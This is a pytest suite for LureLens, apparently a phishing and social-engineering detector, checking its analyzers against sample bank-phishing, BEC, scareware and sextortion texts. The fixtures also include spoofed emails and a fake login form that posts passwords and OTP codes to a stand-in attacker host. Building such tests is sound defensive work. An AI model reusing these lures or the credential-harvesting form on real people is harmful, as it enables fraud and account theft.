"""Comprehensive unit & integration test suite for all 17 LureLens modules."""

from __future__ import annotations

import hashlib
import io
import json
import sys
import zipfile
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

ROOT = Path(__file__).resolve().parents[2]
BACKEND_DIR = ROOT / "backend"

if str(BACKEND_DIR) not in sys.path:
    sys.path.insert(0, str(BACKEND_DIR))

import database  # noqa: E402
from attachment_triage import analyze_attachment  # noqa: E402
from digital_modules import (  # noqa: E402
    analyze_bec,
    analyze_login_page,
    analyze_message,
    analyze_mfa_fatigue,
    analyze_scareware,
    analyze_sextortion,
    analyze_vishing,
    evaluate_deepfake_protocol,
)
from main import app  # noqa: E402
from physical_modules import (  # noqa: E402
    classify_phone_pretext,
    evaluate_found_usb,
    evaluate_insider_quid_pro_quo,
    evaluate_tailgating,
    score_physical_audit,
)
from privacy import mask_sensitive_text  # noqa: E402
from social_eng_engine import analyze_pretext  # noqa: E402
from url_analyzer import analyze_url  # noqa: E402


@pytest.fixture(autouse=True)
def isolated_test_db(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    db_file = tmp_path / "test_lurelens.db"
    monkeypatch.setattr(database, "DB_PATH", str(db_file))
    database.init_db()


def _assert_five_layers(result: dict) -> None:
    assert "layers" in result
    layers = result["layers"]
    for key in ("detection", "manipulation_map", "verdict", "playbook", "learning"):
        assert key in layers
    principles = layers["manipulation_map"]["principles"]
    for p in ("authority", "urgency", "scarcity", "reciprocity", "social_proof", "liking", "commitment", "fear", "reward", "curiosity"):
        assert p in principles
    branches = layers["playbook"]["branches"]
    for b in ("clicked", "entered_password", "opened_file", "sent_money", "gave_info_phone"):
        assert b in branches and len(branches[b]) >= 1
    assert len(layers["learning"]["options"]) == 4


def test_health_and_frontend_served() -> None:
    client = TestClient(app)
    res = client.get("/api/v1/health")
    assert res.status_code == 200
    assert res.json()["status"] == "ok"


def test_all_four_sample_fixtures_and_reports() -> None:
    client = TestClient(app)

    r_az = client.post("/api/v1/samples/az_kapital_bank_phish/run")
    assert r_az.status_code == 200
    az_data = r_az.json()
    assert az_data["verdict"] == "CRITICAL"
    assert az_data["risk_score"] >= 75
    _assert_five_layers(az_data["result"])

    r_bec = client.post("/api/v1/samples/en_ceo_bec_wire/run")
    assert r_bec.status_code == 200
    assert r_bec.json()["verdict"] in {"HIGH RISK", "CRITICAL"}

    r_qr = client.post("/api/v1/samples/quishing_login_qr/run")
    assert r_qr.status_code == 200
    assert r_qr.json()["verdict"] == "CRITICAL"

    r_clean = client.post("/api/v1/samples/clean_legit_notification/run")
    assert r_clean.status_code == 200
    assert r_clean.json()["verdict"] == "CLEAN"
    assert r_clean.json()["risk_score"] < 25

    scan_id = az_data["scan_id"]
    pdf_res = client.get(f"/api/v1/reports/{scan_id}/pdf")
    assert pdf_res.status_code == 200
    assert pdf_res.content.startswith(b"%PDF-")

    dash_pdf = client.get("/api/v1/reports/dashboard/pdf")
    assert dash_pdf.status_code == 200
    assert dash_pdf.content.startswith(b"%PDF-")


def test_trilingual_pretext_and_ai_weak_signal() -> None:
    az = analyze_pretext("Kapital Bank: 24 saat ərzində SMS kod daxil etməsəniz hesabınız bloklanacaq. Heç kimə deməyin.")
    _assert_five_layers(az)
    assert az["language"] == "AZ"
    assert az["risk_score"] >= 75
    for hl in az["highlights"]:
        assert az["analyzed_text"][hl["start"] : hl["end"]] == hl["matched_text"]

    ru = analyze_pretext("Служба безопасности: срочно в течение 24 часов введите код из смс, иначе аккаунт будет заблокирован.")
    _assert_five_layers(ru)
    assert ru["language"] == "RU"
    assert ru["risk_score"] >= 70

    # AI cliche alone without threat indicators must remain CLEAN (weak supporting signal only)
    ai_only = analyze_pretext("Kindly be advised that we thank you for your prompt attention to this matter.")
    assert ai_only["verdict"] == "CLEAN"
    assert ai_only["risk_score"] < 25


def test_digital_modules_coverage() -> None:
    msg = analyze_message("Azərpoçt: bağlamanız gömrükdə saxlanılıb. Telegram-a keçin: https://azerpost-az.xyz/pay", "sms")
    _assert_five_layers(msg)
    assert msg["risk_score"] >= 50

    vish = analyze_vishing("Stay on the line, do not hang up, install AnyDesk and transfer to a safe account.", "Kapital Bank", "+994501112233")
    _assert_five_layers(vish)
    assert vish["risk_score"] >= 75

    login = analyze_login_page(
        "https://kapitalbank.az.login-verify.xyz/auth",
        "<title>Kapital Bank</title><form action='https://evil.xyz/post'><input type='password'/><input name='otp'/></form>",
    )
    _assert_five_layers(login)
    assert login["verdict"] == "CRITICAL"

    bec = analyze_bec("In a meeting, urgent wire to new IBAN AZ11ABCD0000123456789012, keep strictly confidential.", "micros0ft-corp.com", "CEO")
    _assert_five_layers(bec)
    assert bec["risk_score"] >= 75

    scare = analyze_scareware("Windows Defender Alert: PC infected! Call Microsoft Support 1-800-555-0199 and open AnyDesk.")
    _assert_five_layers(scare)
    assert scare["risk_score"] >= 75

    sext = analyze_sextortion("I installed Pegasus on your webcam. Send Bitcoin within 48 hours or I send to all your contacts.")
    _assert_five_layers(sext)
    assert sext["risk_score"] >= 75

    mfa_csv = "\n".join([
        "timestamp,status,country,ip",
        "2026-12-07T02:01:00Z,denied,RU,185.220.101.4",
        "2026-12-07T02:02:00Z,denied,RU,185.220.101.4",
        "2026-12-07T02:03:00Z,denied,RU,185.220.101.4",
        "2026-12-07T02:04:00Z,denied,RU,185.220.101.4",
        "2026-12-07T02:05:00Z,denied,AZ,91.199.1.5",
    ])
    mfa = analyze_mfa_fatigue(mfa_csv)
    _assert_five_layers(mfa)
    assert mfa["verdict"] == "CRITICAL"
    assert mfa["impossible_travel"] is True

    df = evaluate_deepfake_protocol("executive_video", ["unusual_secrecy", "refuses_callback"], "Urgent transfer")
    _assert_five_layers(df)
    assert "does not claim" in df["honest_limitation"]


def test_physical_modules_coverage() -> None:
    tg = evaluate_tailgating("IT Technician", badge_visible=False, escort_confirmed=False, carrying_equipment=True)
    _assert_five_layers(tg)
    assert tg["risk_score"] >= 75

    usb = evaluate_found_usb("Lobby", "Executive Salaries", plugged_in=True)
    _assert_five_layers(usb)
    assert usb["verdict"] == "CRITICAL"

    phone_bad = classify_phone_pretext("Please read me your SMS OTP code and FIN code.", "IT Support")
    _assert_five_layers(phone_bad)
    assert phone_bad["decision"] == "DO_NOT_ANSWER"

    phone_ok = classify_phone_pretext("What are your public office opening hours?", "Visitor")
    assert phone_ok["decision"] == "SAFE_PUBLIC"

    qpq = evaluate_insider_quid_pro_quo("Export customer database and send via Telegram", "500 USD gift card")
    _assert_five_layers(qpq)
    assert qpq["risk_score"] >= 50

    audit = score_physical_audit({"badge_enforced": True, "visitor_escort": False, "clean_desk": False})
    _assert_five_layers(audit)
    assert audit["posture_score"] == 18


def test_pii_masking_campaigns_and_stix_export() -> None:
    masked = mask_sensitive_text("IBAN AZ11ABCD0000123456789012 card 4169 8822 1133 4455 phone +994501234567", mask_emails=False)
    assert "56789012" not in masked
    assert "8822" not in masked
    assert "12345" not in masked

    client = TestClient(app)
    client.post("/api/v1/samples/az_kapital_bank_phish/run")
    client.post("/api/v1/url/analyze", json={"url": "https://kapitalbank-verify-az.xyz/login", "persist": True})

    cmp_res = client.get("/api/v1/intelligence/campaigns")
    assert cmp_res.status_code == 200
    assert cmp_res.json()["total_campaigns"] >= 1

    stix_res = client.get("/api/v1/intelligence/iocs/export?format=stix2")
    assert stix_res.status_code == 200
    bundle = json.loads(stix_res.text)
    assert bundle["type"] == "bundle"
    assert len(bundle["objects"]) >= 1

    td_res = client.post("/api/v1/intelligence/takedown", json={"domain": "kapitalbank-verify-az.xyz", "brand_name": "Kapital Bank"})
    assert td_res.status_code == 200
    assert "CERT.az" in td_res.json()["cert_az"]


def test_url_homograph_and_attachment_triage() -> None:
    homograph = analyze_url("https://k\u0430pitalbank.az/login", live_check=False)
    _assert_five_layers(homograph)
    assert homograph["risk_score"] >= 50

    pe_bytes = b"MZ" + b"\x90" * 64
    double_ext = analyze_attachment("faktura.pdf.exe", pe_bytes)
    _assert_five_layers(double_ext)
    assert double_ext["sha256"] == hashlib.sha256(pe_bytes).hexdigest()

    zip_buf = io.BytesIO()
    with zipfile.ZipFile(zip_buf, "w") as zf:
        zf.writestr("faktura.pdf.vbs", "MsgBox 1")
    zip_res = analyze_attachment("docs.zip", zip_buf.getvalue())
    assert "faktura.pdf.vbs" in zip_res["zip_inspection"]["dangerous_entries"]


def test_local_folder_watcher_real_eml(tmp_path: Path) -> None:
    watch_dir = tmp_path / "mail_drop"
    watch_dir.mkdir()
    eml_path = watch_dir / "suspicious_bank.eml"
    eml_path.write_text(
        "\r\n".join([
            'From: "Kapital Bank Security" <alert@evil-kapital-verify.xyz>',
            "Reply-To: attacker@mail-verify.xyz",
            "Subject: Hesabiniz bloklanacaq - tecili tesdiq",
            "Authentication-Results: spf=fail dkim=fail dmarc=fail",
            "",
            "24 saat erzinde SMS kod daxil etmeseniz kartiniz bloklanacaq: https://kapitalbank-az-verify.xyz/otp",
        ]),
        encoding="utf-8",
    )

    client = TestClient(app)
    res = client.post(
        "/api/v1/mail/folder/start",
        json={"folder_path": str(watch_dir), "department": "Finance", "interval_sec": 5},
    )
    try:
        assert res.status_code == 200
        body = res.json()
        assert body["running"] is True
        assert body["total_scanned"] >= 1
        assert body["total_alerts"] >= 1
        assert body["recent_items"][0]["risk_score"] >= 50

        st = client.get("/api/v1/mail/status")
        assert st.status_code == 200
        assert st.json()["folder"]["running"] is True
    finally:
        client.post("/api/v1/mail/folder/stop")


def test_imap_inbox_scan_with_mocked_server(monkeypatch: pytest.MonkeyPatch) -> None:
    import mail_monitor

    sample_raw = (
        b'From: "ABB Support" <support@abb-verify-portal.xyz>\r\n'
        b"Reply-To: helpdesk@gmail.com\r\n"
        b"Message-ID: <mock-msg-101@abb-verify-portal.xyz>\r\n"
        b"Subject: Urgent Password Reset Required\r\n"
        b"Authentication-Results: spf=fail dmarc=fail\r\n\r\n"
        b"Verify your OTP immediately within 24 hours or account is suspended: https://abb-bank-az.xyz/login\r\n"
    )

    class FakeImapConn:
        def login(self, _user: str, _pw: str) -> tuple[str, list[bytes]]:
            return "OK", [b"Logged in"]

        def select(self, _folder: str, readonly: bool = True) -> tuple[str, list[bytes]]:
            assert readonly is True
            return "OK", [b"1"]

        def uid(self, cmd: str, *_args: object) -> tuple[str, list[object]]:
            if cmd == "SEARCH":
                return "OK", [b"101"]
            if cmd == "FETCH":
                return "OK", [(b"101 (BODY[] {256})", sample_raw)]
            return "NO", []

        def logout(self) -> tuple[str, list[bytes]]:
            return "BYE", [b"Logout"]

    monkeypatch.setattr(mail_monitor, "_connect_imap", lambda *a, **kw: FakeImapConn())

    client = TestClient(app)
    res = client.post(
        "/api/v1/mail/imap/scan",
        json={
            "host": "imap.gmail.com",
            "port": 993,
            "email": "analyst@company.az",
            "password": "app-password-only-in-memory",
            "folder": "INBOX",
            "limit": 5,
            "unseen_only": False,
            "department": "IT",
        },
    )
    assert res.status_code == 200
    data = res.json()
    assert data["scanned_count"] == 1
    assert data["alert_count"] == 1
    item = data["items"][0]
    assert item["risk_score"] >= 75
    assert item["verdict"] == "CRITICAL"

    saved = client.get(f"/api/v1/scans/{item['scan_id']}")
    assert saved.status_code == 200
    assert saved.json()["result"]["verdict"] == "CRITICAL"
